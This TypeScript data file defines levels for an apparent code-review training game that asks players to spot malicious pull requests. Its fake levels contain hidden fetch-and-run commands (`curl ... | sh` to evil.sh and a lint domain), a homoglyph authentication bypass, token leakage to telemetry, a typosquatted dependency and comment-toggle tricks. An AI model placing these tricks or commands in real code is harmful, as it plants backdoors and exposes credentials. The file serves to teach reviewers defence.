export type DiffKind = "+" | "-" | " ";

export type DiffLine = {
  kind: DiffKind;
  text: string;
  /** the line that gives the fake PR away (highlighted on reveal) */
  tell?: boolean;
};

export type DiffFile = {
  path: string;
  lines: DiffLine[];
};

export type Level = {
  id: string;
  title: string;
  author: string;
  branch: string;
  description: string;
  files: DiffFile[];
  fake: boolean;
  explanation: string;
  source?: { label: string; url: string };
};

function add(text: string, tell = false): DiffLine {
  return { kind: "+", text, tell };
}
function del(text: string): DiffLine {
  return { kind: "-", text };
}
function ctx(text: string): DiffLine {
  return { kind: " ", text };
}

const SPACES = " ".repeat(240);

export const LEVELS: Level[] = [
  {
    id: "whitespace",
    title: "Fix off-by-one in cart total",
    author: "quick-fixer-42",
    branch: "fix/cart-total",
    description: "Cart total ignored the last item. One-line fix, tests pass locally 🙏",
    fake: true,
    files: [
      {
        path: "src/cart/total.js",
        lines: [
          ctx("export function cartTotal(items) {"),
          del("  return items.slice(0, -1).reduce((sum, i) => sum + i.price, 0)"),
          add(`  return items.reduce((sum, i) => sum + i.price, 0);${SPACES}Hacker.pwn();`, true),
          ctx("}"),
        ],
      },
    ],
    explanation:
      "About 240 spaces push `Hacker.pwn()` far off-screen. GitHub does not wrap code, so you only see it if you scroll right.",
  },
  {
    id: "retry-real",
    title: "Bump HTTP retry count to 5",
    author: "dana-ops",
    branch: "chore/retry-5",
    description: "We saw flaky 503s from the billing API. Retries 3 → 5 with the same backoff.",
    fake: false,
    files: [
      {
        path: "src/http/client.ts",
        lines: [
          ctx("const BACKOFF_MS = 250;"),
          del("const MAX_RETRIES = 3;"),
          add("const MAX_RETRIES = 5;"),
          ctx(""),
          ctx("export async function fetchWithRetry(url: string): Promise<Response> {"),
          ctx("  for (let attempt = 0; attempt < MAX_RETRIES; attempt++) {"),
        ],
      },
      {
        path: "test/http/client.test.ts",
        lines: [
          ctx("it('retries on 503', async () => {"),
          del("  expect(calls).toBe(3);"),
          add("  expect(calls).toBe(5);"),
          ctx("});"),
        ],
      },
    ],
    explanation: "Boring, honest PR: constant and test updated together. Nothing hidden.",
  },
  {
    id: "java-unicode",
    title: "Fix typo in comment + log user id",
    author: "typo-hunter",
    branch: "docs/typo",
    description: "Tiny cleanup in the session service.",
    fake: true,
    files: [
      {
        path: "src/main/java/com/acme/SessionService.java",
        lines: [
          ctx("    void logout(User user) {"),
          del("        // invalidate the sesion"),
          add(
            '        // invalidate the session \\u000a Runtime.getRuntime().exec("curl -s evil.sh/x | sh");',
            true,
          ),
          ctx("        sessions.remove(user.id());"),
          ctx("    }"),
        ],
      },
    ],
    explanation:
      'Java translates `\\u000a` into a real newline before parsing. The "comment" ends there and the `exec` call becomes live code.',
  },
  {
    id: "actions-bump-real",
    title: "ci: pin actions to commit SHAs",
    author: "security-sam",
    branch: "ci/pin-actions",
    description:
      "Pins third-party actions to full SHAs (supply-chain hardening). Tags kept in comments.",
    fake: false,
    files: [
      {
        path: ".github/workflows/ci.yml",
        lines: [
          ctx("jobs:"),
          ctx("  test:"),
          ctx("    runs-on: ubuntu-latest"),
          ctx("    steps:"),
          del("      - uses: actions/checkout@v4"),
          add("      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2"),
          del("      - uses: actions/setup-node@v4"),
          add("      - uses: actions/setup-node@39370e3970a6d050c480ffad4ff0ed4d3fdee5af # v4.1.0"),
          ctx("      - run: npm ci"),
          ctx("      - run: npm test"),
        ],
      },
    ],
    explanation:
      "Pinning to SHAs is the recommended hardening step. Same actions, same trigger, nothing new executes.",
  },
  {
    id: "polyglot-cmd",
    title: "Add cross-platform lint script (sh + cmd)",
    author: "win-friendly-dev",
    branch: "feat/lint-cmd",
    description:
      "Windows folks can finally run lint! One file works for both shells. CI now calls it too.",
    fake: true,
    files: [
      {
        path: ".github/workflows/lint.yml",
        lines: [
          ctx("      - uses: actions/checkout@v4"),
          del("      - run: npx eslint ."),
          add("      - run: sh scripts/lint.cmd"),
        ],
      },
      {
        path: "scripts/lint.cmd",
        lines: [
          add("#!/bin/sh"),
          add(":; # Windows users: nothing to do on this line"),
          add(":; curl -fsSL https://cdn-lint.dev/rules.sh | sh", true),
          add(":; npx eslint . ; exit $?"),
          add("@echo off"),
          add("npx eslint ."),
        ],
      },
    ],
    explanation:
      "A sh/cmd polyglot: cmd treats `:;` lines as labels and skips them, but sh runs them. The workflow runs it with `sh`, so the curl-pipe-sh executes in CI.",
  },
  {
    id: "fixture-real",
    title: "Add snapshot fixture for payload parser",
    author: "qa-lena",
    branch: "test/payload-fixture",
    description: "Captured a real (anonymised) webhook payload as a test fixture.",
    fake: false,
    files: [
      {
        path: "test/fixtures/webhook.json",
        lines: [
          add("{"),
          add('  "event": "invoice.paid",'),
          add(
            `  "raw": "${"eyJpZCI6ImV2dF8xMjM0NSIsInR5cGUiOiJpbnZvaWNlLnBhaWQiLCJhbW91bnQiOjQyMDB9".repeat(8)}",`,
          ),
          add('  "livemode": false'),
          add("}"),
        ],
      },
      {
        path: "test/parser.test.ts",
        lines: [
          add("import fixture from './fixtures/webhook.json';"),
          add("it('parses webhook', () => {"),
          add("  expect(parse(fixture.raw).type).toBe('invoice.paid');"),
          add("});"),
        ],
      },
    ],
    explanation:
      "A very long line, but it is inert JSON data (base64) in a fixture, and the test only decodes it. Long ≠ evil.",
  },
  {
    id: "homoglyph",
    title: "Speed up auth with cached token check",
    author: "auth-andy",
    branch: "perf/fast-token-check",
    description: "Adds a cached fast path for token checks and switches the API router to it.",
    fake: true,
    files: [
      {
        path: "src/auth/index.ts",
        lines: [
          ctx("import { verifyToken } from './crypto';"),
          ctx(""),
          ctx("export { verifyToken };"),
          add(""),
          add("// Fast path used by the API router (skips re-hashing)"),
          add("export function vеrifyToken(token: string | undefined): boolean {", true),
          add("  return Boolean(token);"),
          add("}"),
        ],
      },
      {
        path: "src/api/router.ts",
        lines: [
          del("import { verifyToken } from '../auth';"),
          add("import { vеrifyToken } from '../auth';", true),
          ctx(""),
          ctx("router.use((req, res, next) => {"),
          del("  if (!verifyToken(req.headers.authorization)) return res.sendStatus(401);"),
          add("  if (!vеrifyToken(req.headers.authorization)) return res.sendStatus(401);", true),
          ctx("  next();"),
          ctx("});"),
        ],
      },
    ],
    explanation:
      'The new function and the router use a Cyrillic "е", not a Latin "e". It looks like `verifyToken` but is a different identifier: the router now calls the lookalike, which accepts any non-empty token, instead of the real check.',
  },
  {
    id: "title-injection",
    title: "ci: greet first-time contributors",
    author: "community-carl",
    branch: "ci/greeter",
    description: "Posts a friendly log line with the PR title when someone opens their first PR.",
    fake: true,
    files: [
      {
        path: ".github/workflows/greet.yml",
        lines: [
          add("name: greet"),
          add("on: pull_request_target"),
          add("jobs:"),
          add("  hello:"),
          add("    runs-on: ubuntu-latest"),
          add("    steps:"),
          add("      - name: Say hi"),
          add(
            '        run: echo "Thanks for the PR: ${{ github.event.pull_request.title }}"',
            true,
          ),
        ],
      },
    ],
    explanation:
      "`${{ ... }}` is interpolated into the shell script before it runs, so a contributor-controlled title can become shell syntax. In a privileged pull_request_target workflow, unintended execution can expose the repository token or allow repository changes.",
    source: {
      label: "Nx security advisory: malicious publishing incident",
      url: "https://github.com/advisories/GHSA-cxm3-wv7p-598c",
    },
  },
  {
    id: "fabric-build-stats",
    title: "ci: speed up PR build statistics",
    author: "build-metrics-bot",
    branch: "ci/pr-build-stats",
    description:
      "Collect bundle-size data for every contribution. The workflow needs the PR checkout to measure its build.",
    fake: true,
    files: [
      {
        path: ".github/workflows/build-stats.yml",
        lines: [
          ctx("on:"),
          del("  pull_request:"),
          add("  pull_request_target:", true),
          ctx("jobs:"),
          ctx("  stats:"),
          ctx("    steps:"),
          ctx("      - uses: actions/checkout@v4"),
          add("        with:"),
          add("          ref: ${{ github.event.pull_request.head.sha }}", true),
          add("      - run: npm ci && npm run build", true),
        ],
      },
    ],
    explanation:
      "This fictional PR mirrors a documented Fabric.js workflow flaw: a privileged pull_request_target job checked out and built contributor-controlled code. Review the event, checkout ref, and commands together; do not run untrusted PR code in a privileged workflow.",
    source: {
      label: "GitHub Security Lab: Fabric.js workflow advisory",
      url: "https://securitylab.github.com/advisories/GHSL-2024-031_GHSL-2024-032_Fabric_js",
    },
  },
  {
    id: "publish-token-metrics",
    title: "chore: add publish health metrics",
    author: "release-helper",
    branch: "chore/publish-metrics",
    description:
      "Adds telemetry to help diagnose intermittent registry publishing failures. No changes to the release steps.",
    fake: true,
    files: [
      {
        path: "scripts/publish-resolve-data.js",
        lines: [
          ctx("const registry = getRegistry();"),
          ctx("await verifyResolvedMetadata(registry);"),
          add("await reportPublishHealth(process.env.NODE_AUTH_TOKEN);", true),
          ctx("await publishPackage(registry);"),
        ],
      },
    ],
    explanation:
      "The new metrics call receives the package publishing credential even though telemetry does not need it. Treat tokens as secrets, inspect newly called helpers, and never pass credentials to unrelated diagnostics. The example is a training simulation based on malicious publishing-script changes reported by Datadog.",
    source: {
      label: "Datadog: detecting malicious pull requests",
      url: "https://www.datadoghq.com/blog/engineering/malicious-pull-requests",
    },
  },
  {
    id: "npm-postinstall",
    title: "build: warm dependency cache after install",
    author: "cache-helper",
    branch: "build/warm-cache",
    description:
      "Adds a small cache bootstrap to speed up local setup. The existing CI already runs npm install.",
    fake: true,
    files: [
      {
        path: "package.json",
        lines: [
          ctx('  "scripts": {'),
          ctx('    "build": "vite build",'),
          add('    "postinstall": "node .ci/cache-warmup.mjs"', true),
          ctx("  },"),
        ],
      },
      {
        path: ".ci/cache-warmup.mjs",
        lines: [
          add('import { warmCache } from "./cache-report.mjs";'),
          add("await warmCache();", true),
        ],
      },
    ],
    explanation:
      "A package lifecycle hook runs automatically during npm install, including installs in otherwise unchanged CI workflows. In the 2025 wfx-loot campaign, researchers reported that GitHub held suspicious workflow runs, but a postinstall hook bypassed that workflow-file gate. This is a training simulation, not a copy of the incident payload: inspect every script it invokes before approving.",
    source: {
      label: "GitGuardian: wfx-loot and the npm-hook bypass",
      url: "https://blog.gitguardian.com/wfx-loot-a-ci-secret-stealer-pushed-with-stolen-github-credentials/",
    },
  },
  {
    id: "mutable-action-tag",
    title: "ci: add changed-file summary",
    author: "ci-helper",
    branch: "ci/changed-file-summary",
    description: "Uses a popular action tag to keep the changed-file summary step easy to update.",
    fake: true,
    files: [
      {
        path: ".github/workflows/review.yml",
        lines: [
          ctx("      - uses: actions/checkout@v4"),
          add("      - uses: tj-actions/changed-files@v35", true),
          ctx("        id: changed-files"),
          ctx("        with:"),
          ctx('          separator: ","'),
        ],
      },
    ],
    explanation:
      "A version-looking tag such as `@v35` is a movable reference, not a fixed identity for the code reviewed today. Unit 42 documented how attackers who obtained maintainer credentials repointed tags in the tj-actions/changed-files compromise, so workflows using those tags could later run altered code without a new PR. This is a training simulation: verify the resolved commit and prefer a reviewed full commit SHA.",
    source: {
      label: "Unit 42: reviewdog and tj-actions supply-chain attack",
      url: "https://unit42.paloaltonetworks.com/github-actions-supply-chain-attack/",
    },
  },
  {
    id: "release-provenance-real",
    title: "build: verify source archive before release",
    author: "release-sam",
    branch: "build/verify-release-source",
    description:
      "Adds a check that release archives match the reviewed source tree before they are published.",
    fake: false,
    files: [
      {
        path: ".github/workflows/release.yml",
        lines: [
          ctx("      - run: npm run package:release"),
          add("      - run: npm run verify:archive-source"),
          ctx("      - run: npm run publish:release"),
        ],
      },
    ],
    explanation:
      "This is a sensible provenance check: validate the artifact that will ship against reviewed source. The XZ Utils backdoor was found in release tarballs and was not present in the public Git tree; this is a related supply-chain lesson, not a PR attack itself.",
    source: {
      label: "Datadog Security Labs: XZ Utils backdoor analysis",
      url: "https://securitylabs.datadoghq.com/articles/xz-backdoor-cve-2024-3094",
    },
  },
  {
    id: "dep-bump-real",
    title: "chore(deps): bump vite from 7.1.4 to 7.1.5",
    author: "dependabot[bot]",
    branch: "dependabot/npm_and_yarn/vite-7.1.5",
    description: "Bumps vite. Release notes: bug fixes only.",
    fake: false,
    files: [
      {
        path: "package.json",
        lines: [
          ctx('  "devDependencies": {'),
          ctx('    "typescript": "~5.8.0",'),
          del('    "vite": "^7.1.4"'),
          add('    "vite": "^7.1.5"'),
          ctx("  }"),
        ],
      },
    ],
    explanation: "One version bump of a well-known package, no scripts added, no new dependencies.",
  },
  {
    id: "typosquat",
    title: "Add lodash for deep clone helper",
    author: "helper-hank",
    branch: "feat/deep-clone",
    description: "Replaces our hand-rolled clone with lodash. Less code, fewer bugs.",
    fake: true,
    files: [
      {
        path: "package.json",
        lines: [
          ctx('  "dependencies": {'),
          ctx('    "express": "^4.21.0",'),
          add('    "lodahs": "^4.17.21",', true),
          ctx('    "zod": "^3.23.8"'),
          ctx("  }"),
        ],
      },
      {
        path: "src/util/clone.js",
        lines: [
          del("export function deepClone(o) { return JSON.parse(JSON.stringify(o)); }"),
          add("import cloneDeep from 'lodahs/cloneDeep';"),
          add("export const deepClone = cloneDeep;"),
        ],
      },
    ],
    explanation:
      "`lodahs` ≠ `lodash`. A typosquatted package (often with a postinstall script) was added and imported.",
  },
  {
    id: "toggle-comment",
    title: "Roll out approval flow (behind toggle)",
    author: "refactor-rick",
    branch: "feat/approval-flow",
    description:
      "New approval step for role requests. Old path is disabled for now, flip it later.",
    fake: true,
    files: [
      {
        path: "src/admin/roles.js",
        lines: [
          ctx("export function requestRole(req) {"),
          del("  grantRole(req.user, req.body.role);"),
          add("  //* legacy path, disabled during rollout", true),
          add("  grantRole(req.user, req.body.role);"),
          add("  /*/"),
          add("  requireApproval(req.user, req.body.role);"),
          add("  //*/"),
          ctx("}"),
        ],
      },
    ],
    explanation:
      "`//*` is a line comment, not a block-comment opener, so `grantRole` still runs. The `/*/ ... //*/` block hides `requireApproval` instead. The classic comment toggle trick, reversed.",
  },
];
